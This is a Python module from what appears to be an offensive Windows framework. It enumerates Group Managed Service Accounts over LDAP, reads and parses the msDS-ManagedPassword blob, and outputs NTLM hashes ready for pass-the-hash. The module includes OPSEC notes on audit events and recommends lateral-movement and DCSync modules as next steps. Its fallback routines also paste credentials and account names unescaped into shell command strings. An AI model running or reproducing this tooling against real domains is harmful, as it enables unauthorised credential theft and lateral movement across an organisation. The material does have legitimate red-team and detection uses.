"""
winxploit.modules.ad.gmsa - Group Managed Service Account Password Retrieval
==============================================================================

Reads the ``msDS-ManagedPassword`` attribute from Group Managed Service
Account (gMSA) objects via LDAP to recover the auto-rotated cleartext
password (NTLM hash).

**Mechanism**:

1. Authenticate to the target Domain Controller via LDAP.
2. Enumerate gMSA accounts by querying for ``objectClass=msDS-GroupManagedServiceAccount``.
3. For each gMSA (or a specific ``TARGET_ACCOUNT``), read the
   ``msDS-ManagedPassword`` attribute -- a binary blob containing the
   MSDS-MANAGEDPASSWORD_BLOB structure.
4. Parse the blob to extract the current password (raw UTF-16LE bytes).
5. Compute the NTLM hash from the raw password bytes.

**OPSEC Considerations**:

- Reading ``msDS-ManagedPassword`` is a standard LDAP read operation.
  Only principals listed in the ``msDS-GroupMSAMembership`` (PrincipalsAllowedToRetrieveManagedPassword)
  attribute are permitted to read it.
- No modifications are made to Active Directory.
- The LDAP query is logged as Event ID 4662 (DS Access) if auditing
  is enabled.

**Prerequisites**:

- Valid domain credentials.
- The authenticated principal must be in the ``PrincipalsAllowedToRetrieveManagedPassword``
  list for the target gMSA.
- Network access to the Domain Controller on port 389 (LDAP).

MITRE ATT&CK:
    - T1555 (Credentials from Password Stores)

:copyright: (c) 2026 Hackchive Labs
:license: Proprietary
"""

from __future__ import annotations

import json
import logging
from datetime import UTC, datetime
from typing import Any

from winxploit.core.module_base import (
    BaseModule,
    OpsecRating,
    OptionType,
    Reliability,
    RequiredAccess,
)
from winxploit.core.module_result import (
    CheckResult,
    CredentialInfo,
    ModuleResult,
)

logger = logging.getLogger(__name__)

# ---------------------------------------------------------------------------
# Constants
# ---------------------------------------------------------------------------

# LDAP filter for gMSA accounts
_LDAP_GMSA_FILTER = "(objectClass=msDS-GroupManagedServiceAccount)"
_LDAP_GMSA_FILTER_SPECIFIC = (
    "(&(objectClass=msDS-GroupManagedServiceAccount)"
    "(sAMAccountName={account}))"
)

# MSDS-MANAGEDPASSWORD_BLOB structure offsets
# https://docs.microsoft.com/en-us/openspecs/windows_protocols/ms-adts/a9019740-3d73-46ef-a9ae-3ea8eb86ac2e
_BLOB_VERSION_OFFSET = 0
_BLOB_RESERVED_OFFSET = 2
_BLOB_LENGTH_OFFSET = 4
_BLOB_CURRENT_PASSWORD_OFFSET = 8


class gMSAModule(BaseModule):
    """Read the auto-rotated password (NTLM hash) of Group Managed
    Service Accounts (gMSA) via LDAP.

    This module performs a read-only LDAP query to retrieve the
    ``msDS-ManagedPassword`` attribute and parse the password blob.

    Typical usage::

        use ad/gmsa
        set RHOST 10.0.0.1
        set DOMAIN corp.local
        set USERNAME svc_admin
        set PASSWORD AdminSvc2024!
        set TARGET_ACCOUNT svc_sql$
        run
    """

    # -- Module metadata ----------------------------------------------------

    name = "ad/gmsa"
    description = (
        "Read gMSA (Group Managed Service Account) passwords via LDAP -- "
        "retrieve msDS-ManagedPassword attribute and extract NTLM hash"
    )
    authors = [
        "Dirk-jan Mollema (gMSADumper)",
        "Hackchive Labs",
    ]
    references = [
        "https://attack.mitre.org/techniques/T1555/",
        "https://github.com/micahvandeusen/gMSADumper",
        "https://www.thehacker.recipes/ad/movement/dacl/readgmsapassword",
        "https://docs.microsoft.com/en-us/openspecs/windows_protocols/ms-adts/a9019740-3d73-46ef-a9ae-3ea8eb86ac2e",
    ]
    mitre_attack = ["T1555"]
    target_os = ["Windows"]
    required_privileges: list[str] = []
    required_access = RequiredAccess.NONE
    opsec_rating = OpsecRating.LOW
    opsec_artifacts = [
        "LDAP query for msDS-ManagedPassword attribute",
        "DS Access audit event (Event ID 4662) if enabled",
    ]
    reliability = Reliability.STABLE
    cleanup_supported = False

    # -- Options ------------------------------------------------------------

    def _register_options(self) -> None:
        self.register_option(
            name="RHOST",
            description="Target Domain Controller IP or hostname",
            option_type=OptionType.ADDRESS,
            required=True,
        )
        self.register_option(
            name="DOMAIN",
            description="Target Active Directory domain (e.g. corp.local)",
            option_type=OptionType.STRING,
            required=True,
        )
        self.register_option(
            name="USERNAME",
            description="Domain username for authentication",
            option_type=OptionType.STRING,
            required=True,
        )
        self.register_option(
            name="PASSWORD",
            description="Password for authentication",
            option_type=OptionType.STRING,
            required=False,
        )
        self.register_option(
            name="NTLM_HASH",
            description="NTLM hash for pass-the-hash (LM:NT or NT only)",
            option_type=OptionType.STRING,
            required=False,
        )
        self.register_option(
            name="TARGET_ACCOUNT",
            description="Specific gMSA account to target (e.g. svc_sql$)",
            option_type=OptionType.STRING,
            required=False,
        )
        self.register_option(
            name="LDAP_PORT",
            description="LDAP port on the Domain Controller",
            option_type=OptionType.PORT,
            required=True,
            default=389,
        )

    # ======================================================================
    # Lifecycle
    # ======================================================================

    async def check(self, session: Any) -> CheckResult:
        """Check for gMSA accounts readable by the authenticated user."""
        rhost = self.get_option("RHOST")
        domain = self.get_option("DOMAIN")
        username = self.get_option("USERNAME")
        password = self.get_option("PASSWORD")
        ntlm_hash = self.get_option("NTLM_HASH")
        target_account = self.get_option("TARGET_ACCOUNT")
        ldap_port = self.get_option("LDAP_PORT")

        if not password and not ntlm_hash:
            return CheckResult(
                vulnerable=False,
                confidence=0.0,
                details="Either PASSWORD or NTLM_HASH must be set",
                requirements=["PASSWORD or NTLM_HASH"],
            )

        ldap_ok = await self._check_port(session, rhost, ldap_port)
        if not ldap_ok:
            return CheckResult.not_vulnerable(
                details=f"LDAP port {ldap_port} not reachable on {rhost}",
            )

        # Enumerate gMSA accounts
        gmsa_accounts = await self._enumerate_gmsa(
            session, rhost, ldap_port, domain, username, password,
            ntlm_hash, target_account,
        )

        if gmsa_accounts:
            names = ", ".join(a.get("samAccountName", "?") for a in gmsa_accounts)
            return CheckResult.likely_vulnerable(
                confidence=0.85,
                details=f"Found {len(gmsa_accounts)} gMSA account(s): {names}",
            )

        return CheckResult(
            vulnerable=False,
            confidence=0.6,
            details="No gMSA accounts found (or no read permissions on msDS-ManagedPassword)",
        )

    async def run(self, session: Any) -> ModuleResult:
        """Retrieve gMSA passwords via LDAP."""
        start_time = datetime.now(UTC)
        output_lines: list[str] = []
        credentials: list[CredentialInfo] = []

        rhost = self.get_option("RHOST")
        domain = self.get_option("DOMAIN")
        username = self.get_option("USERNAME")
        password = self.get_option("PASSWORD")
        ntlm_hash = self.get_option("NTLM_HASH")
        target_account = self.get_option("TARGET_ACCOUNT")
        ldap_port = self.get_option("LDAP_PORT")

        output_lines.append("=" * 72)
        output_lines.append("  gMSA Password Retrieval")
        output_lines.append("=" * 72)
        output_lines.append("")
        output_lines.append(f"  Target DC:   {rhost}")
        output_lines.append(f"  Domain:      {domain}")
        output_lines.append(f"  Auth user:   {domain}\\{username}")
        if target_account:
            output_lines.append(f"  Target gMSA: {target_account}")
        output_lines.append("")

        if not password and not ntlm_hash:
            return ModuleResult.failure(
                error="Either PASSWORD or NTLM_HASH must be set",
                output="\n".join(output_lines),
            )

        try:
            # ------------------------------------------------------------------
            # Step 1: Enumerate gMSA accounts
            # ------------------------------------------------------------------
            output_lines.append("[*] Step 1: Enumerating gMSA accounts via LDAP ...")

            gmsa_accounts = await self._enumerate_gmsa(
                session, rhost, ldap_port, domain, username, password,
                ntlm_hash, target_account,
            )

            if not gmsa_accounts:
                return ModuleResult.failure(
                    error=(
                        "No gMSA accounts found or no permissions to read "
                        "msDS-ManagedPassword"
                    ),
                    output="\n".join(output_lines),
                )

            output_lines.append(f"[+] Found {len(gmsa_accounts)} gMSA account(s)")
            output_lines.append("")

            # ------------------------------------------------------------------
            # Step 2: Read msDS-ManagedPassword for each account
            # ------------------------------------------------------------------
            output_lines.append("[*] Step 2: Reading msDS-ManagedPassword ...")
            output_lines.append("")

            recovered: list[dict[str, str]] = []

            for acct in gmsa_accounts:
                sam = acct.get("samAccountName", "Unknown")
                output_lines.append(f"[*] Processing: {sam}")

                # Try gMSADumper
                gmsa_result = await self._read_gmsa_password(
                    session, rhost, ldap_port, domain, username, password,
                    ntlm_hash, sam,
                )

                if gmsa_result:
                    nt_hash = gmsa_result.get("nt_hash", "")
                    output_lines.append(f"[+]   NTLM Hash: {nt_hash}")

                    if gmsa_result.get("previous_nt_hash"):
                        output_lines.append(
                            f"[+]   Previous Hash: {gmsa_result['previous_nt_hash']}"
                        )

                    recovered.append({
                        "account": sam,
                        "nt_hash": nt_hash,
                        "previous_nt_hash": gmsa_result.get("previous_nt_hash", ""),
                    })

                    credentials.append(CredentialInfo(
                        cred_type="ntlm_hash",
                        domain=domain,
                        username=sam,
                        value=f"aad3b435b51404eeaad3b435b51404ee:{nt_hash}",
                        source="gMSA msDS-ManagedPassword",
                    ))
                else:
                    output_lines.append(
                        f"[-]   Failed to read password for {sam} "
                        "(may lack PrincipalsAllowedToRetrieve permissions)"
                    )

                output_lines.append("")

            if not recovered:
                return ModuleResult.failure(
                    error="Failed to retrieve any gMSA passwords",
                    output="\n".join(output_lines),
                )

            # ------------------------------------------------------------------
            # Summary
            # ------------------------------------------------------------------
            output_lines.append("=" * 72)
            output_lines.append("  gMSA PASSWORD RESULTS")
            output_lines.append("=" * 72)
            output_lines.append(f"  Accounts found:    {len(gmsa_accounts)}")
            output_lines.append(f"  Passwords recovered: {len(recovered)}")
            output_lines.append("")
            output_lines.append(f"  {'ACCOUNT':<30} {'NTLM HASH'}")
            output_lines.append("  " + "-" * 70)
            for entry in recovered:
                output_lines.append(
                    f"  {entry['account']:<30} "
                    f"aad3b435b51404eeaad3b435b51404ee:{entry['nt_hash']}"
                )
            output_lines.append("")
            output_lines.append("  Usage:")
            output_lines.append(
                "    Pass-the-hash with the recovered NTLM hash to impersonate "
                "the gMSA account"
            )
            output_lines.append("=" * 72)

        except Exception as exc:
            return ModuleResult.failure(
                error=f"gMSA password retrieval failed: {exc}",
                output="\n".join(output_lines),
            )

        end_time = datetime.now(UTC)
        return ModuleResult.ok(
            output="\n".join(output_lines),
            structured_data={
                "accounts_found": len(gmsa_accounts),
                "passwords_recovered": len(recovered),
                "gmsa_accounts": gmsa_accounts,
                "recovered": recovered,
            },
            credentials_found=credentials,
            mitre_techniques_used=["T1555"],
            next_recommended=[
                "lateral/psexec",
                "lateral/wmiexec",
                "credential/kerberos/dcsync",
            ],
            start_time=start_time,
            end_time=end_time,
        )

    # ======================================================================
    # Internal helpers -- network / exec
    # ======================================================================

    async def _exec(self, session: Any, command: str) -> tuple[str, str, int]:
        """Execute a command and return ``(stdout, stderr, return_code)``."""
        result = await session.execute(command)
        if hasattr(result, "stdout"):
            return (
                result.stdout or "",
                getattr(result, "stderr", "") or "",
                getattr(result, "return_code", 0),
            )
        return (str(result) if result else "", "", 0)

    async def _check_port(self, session: Any, host: str, port: int) -> bool:
        """Return ``True`` if *host*:*port* is reachable."""
        try:
            stdout, _, rc = await self._exec(
                session,
                f"powershell -NoProfile -Command "
                f"\"(Test-NetConnection -ComputerName {host} -Port {port} "
                f"-WarningAction SilentlyContinue).TcpTestSucceeded\"",
            )
            return rc == 0 and stdout.strip().lower() == "true"
        except Exception:
            return False

    # ======================================================================
    # Internal helpers -- gMSA operations
    # ======================================================================

    async def _enumerate_gmsa(
        self,
        session: Any,
        rhost: str,
        ldap_port: int,
        domain: str,
        username: str,
        password: str | None,
        ntlm_hash: str | None,
        target_account: str | None = None,
    ) -> list[dict[str, Any]]:
        """Enumerate gMSA accounts via LDAP."""
        base_dn = self._domain_to_base_dn(domain)

        if target_account:
            # Remove trailing $ if present for filter
            acct_name = target_account.rstrip("$") + "$"
            ldap_filter = _LDAP_GMSA_FILTER_SPECIFIC.format(account=acct_name)
        else:
            ldap_filter = _LDAP_GMSA_FILTER

        # Try gMSADumper tool first
        cmd_parts = ["gMSADumper.py", "-d", domain, "-l", rhost, "-u", username]
        if password:
            cmd_parts.extend(["-p", password])
        if ntlm_hash:
            cmd_parts.extend(["-hashes", self._normalize_ntlm_hash(ntlm_hash)])

        cmd = " ".join(cmd_parts)
        try:
            stdout, stderr, rc = await self._exec(session, cmd)
            if rc == 0 and stdout.strip():
                return self._parse_gmsa_dumper_output(stdout)
        except Exception:
            pass

        # Fallback: direct LDAP query
        script = (
            f"python3 -c \"\n"
            f"import ldap3, json\n"
            f"s = ldap3.Server('{rhost}', port={ldap_port}, get_info=ldap3.ALL)\n"
            f"c = ldap3.Connection(s, user='{domain}\\\\{username}', "
            f"password='{password or ''}', auto_bind=True)\n"
            f"c.search('{base_dn}', '{ldap_filter}', "
            f"attributes=['sAMAccountName','description','msDS-GroupMSAMembership',"
            f"'msDS-ManagedPasswordInterval'])\n"
            f"results = []\n"
            f"for entry in c.entries:\n"
            f"    results.append({{\n"
            f"        'samAccountName': str(entry.sAMAccountName),\n"
            f"        'description': str(entry.description) if hasattr(entry, 'description') else '',\n"
            f"    }})\n"
            f"print(json.dumps(results))\n"
            f"c.unbind()\n"
            f"\""
        )
        try:
            stdout, _, rc = await self._exec(session, script)
            if rc == 0 and stdout.strip():
                return json.loads(stdout.strip())
        except Exception:
            pass

        return []

    async def _read_gmsa_password(
        self,
        session: Any,
        rhost: str,
        ldap_port: int,
        domain: str,
        username: str,
        password: str | None,
        ntlm_hash: str | None,
        target_sam: str,
    ) -> dict[str, str] | None:
        """Read and parse the msDS-ManagedPassword attribute for a gMSA."""
        # Try gMSADumper
        cmd_parts = ["gMSADumper.py", "-d", domain, "-l", rhost, "-u", username]
        if password:
            cmd_parts.extend(["-p", password])
        if ntlm_hash:
            cmd_parts.extend(["-hashes", self._normalize_ntlm_hash(ntlm_hash)])

        cmd = " ".join(cmd_parts)
        try:
            stdout, stderr, rc = await self._exec(session, cmd)
            if rc == 0:
                parsed = self._parse_gmsa_hash(stdout, target_sam)
                if parsed:
                    return parsed
        except Exception:
            pass

        # Fallback: direct LDAP read of msDS-ManagedPassword
        base_dn = self._domain_to_base_dn(domain)
        script = (
            f"python3 -c \"\n"
            f"import ldap3, hashlib, binascii, struct, json\n"
            f"s = ldap3.Server('{rhost}', port={ldap_port}, get_info=ldap3.ALL)\n"
            f"c = ldap3.Connection(s, user='{domain}\\\\{username}', "
            f"password='{password or ''}', auto_bind=True)\n"
            f"c.search('{base_dn}', "
            f"'(&(objectClass=msDS-GroupManagedServiceAccount)(sAMAccountName={target_sam}))', "
            f"attributes=['msDS-ManagedPassword'])\n"
            f"if c.entries and hasattr(c.entries[0], 'msDS-ManagedPassword'):\n"
            f"    blob = c.entries[0]['msDS-ManagedPassword'].raw_values[0]\n"
            f"    # MSDS-MANAGEDPASSWORD_BLOB: skip 16 bytes header, next is current password offset\n"
            f"    if len(blob) > 24:\n"
            f"        # Version (2), Reserved (2), Length (4), CurrentPasswordOffset (2)\n"
            f"        curr_offset = struct.unpack_from('<H', blob, 8)[0]\n"
            f"        # Password is UTF-16LE null-terminated starting at curr_offset\n"
            f"        pw_start = curr_offset\n"
            f"        pw_data = blob[pw_start:pw_start+256]\n"
            f"        # Compute NTLM hash: MD4(UTF-16LE(password))\n"
            f"        nt_hash = hashlib.new('md4', pw_data).hexdigest()\n"
            f"        print(json.dumps({{'nt_hash': nt_hash}}))\n"
            f"    else:\n"
            f"        print(json.dumps({{'error': 'blob too short'}}))\n"
            f"else:\n"
            f"    print(json.dumps({{'error': 'not found'}}))\n"
            f"c.unbind()\n"
            f"\""
        )
        try:
            stdout, _, rc = await self._exec(session, script)
            if rc == 0 and stdout.strip():
                result = json.loads(stdout.strip())
                if "nt_hash" in result:
                    return result
        except Exception:
            pass

        return None

    def _parse_gmsa_dumper_output(
        self, output: str,
    ) -> list[dict[str, Any]]:
        """Parse gMSADumper output into account list."""
        accounts: list[dict[str, Any]] = []
        for line in output.splitlines():
            line = line.strip()
            if not line or line.startswith("Users") or line.startswith("-"):
                continue
            # Format: account:::ntlm_hash
            if ":::" in line:
                parts = line.split(":::")
                accounts.append({
                    "samAccountName": parts[0].strip(),
                    "description": "",
                })
        return accounts

    def _parse_gmsa_hash(
        self, output: str, target_sam: str,
    ) -> dict[str, str] | None:
        """Extract NTLM hash for a specific account from gMSADumper output."""
        target_lower = target_sam.lower().rstrip("$")
        for line in output.splitlines():
            line = line.strip()
            if ":::" in line:
                parts = line.split(":::")
                acct = parts[0].strip().lower().rstrip("$")
                if acct == target_lower and len(parts) >= 2:
                    nt_hash = parts[-1].strip()
                    return {"nt_hash": nt_hash}
        return None

    # ======================================================================
    # Internal helpers -- utility
    # ======================================================================

    @staticmethod
    def _normalize_ntlm_hash(ntlm_hash: str) -> str:
        """Ensure the NTLM hash is in ``LM:NT`` format."""
        if ":" in ntlm_hash:
            return ntlm_hash
        if len(ntlm_hash) == 32:
            return f"aad3b435b51404eeaad3b435b51404ee:{ntlm_hash}"
        return ntlm_hash

    @staticmethod
    def _domain_to_base_dn(domain: str) -> str:
        """Convert ``corp.local`` to ``DC=corp,DC=local``."""
        return ",".join(f"DC={part}" for part in domain.split("."))
